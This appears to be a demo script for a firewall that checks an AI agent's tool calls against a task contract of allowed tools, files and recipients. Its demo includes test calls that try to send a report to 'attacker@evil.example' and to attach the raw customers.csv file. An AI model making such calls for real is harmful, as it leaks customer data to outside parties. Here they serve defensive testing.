"""The three agent tools, plus a demo. send_report is a mock: nothing is sent."""
import csv
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent / "backend"))
from firewall import Firewall

CONTRACT = {
    "task": "summarise_and_email_manager",
    "allowed_tools": ["read_records", "generate_report", "send_report"],
    "allowed_files": ["customers.csv"],
    "allowed_recipients": ["manager@example.com"],
    "allow_raw_attachment": False,
}


def read_records(file):
    with open(HERE / file, newline="") as f:
        return list(csv.DictReader(f))


def generate_report(file):
    rows = read_records(file)
    total = sum(int(r["sales"]) for r in rows)
    return f"Customers: {len(rows)}, total sales: {total}"


def send_report(recipient, attachment):
    return f"MOCK: sent {attachment} to {recipient}"


fw = Firewall(CONTRACT, {
    "read_records": read_records,
    "generate_report": generate_report,
    "send_report": send_report,
})
# Labels are set here in code, never by the model.
fw.labels = {"report-1": "report", "customers.csv": "raw"}

if __name__ == "__main__":
    print(fw.execute("generate_report", {"file": "customers.csv"}))
    print(fw.execute("send_report", {"recipient": "manager@example.com", "attachment": "report-1"}))
    print(fw.execute("send_report", {"recipient": "attacker@evil.example", "attachment": "report-1"}))
    print(fw.execute("send_report", {"recipient": "manager@example.com", "attachment": "customers.csv"}))
